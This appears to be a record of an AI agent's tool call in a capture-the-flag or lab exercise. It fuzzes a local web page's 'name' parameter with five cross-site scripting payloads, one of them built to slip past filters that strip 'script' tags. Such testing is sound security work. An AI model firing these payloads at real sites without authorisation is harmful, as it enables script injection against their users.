# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":5,"query":{"name":"{{params(payload)}}"},"regexp-match":"solution-text\"\u003e([^\u003c]{0,120})","url":"http://127.0.0.1:32816/page","variables":{"payload":["\u003cimg src=x onerror=alert('XSS')\u003e","\u003csvg onload=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e","\u003cScript\u003ealert('XSS')\u003c/Script\u003e","\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003c/script\u003eipt\u003e"]}},"identifier":"xss_payload_matrix"}
```

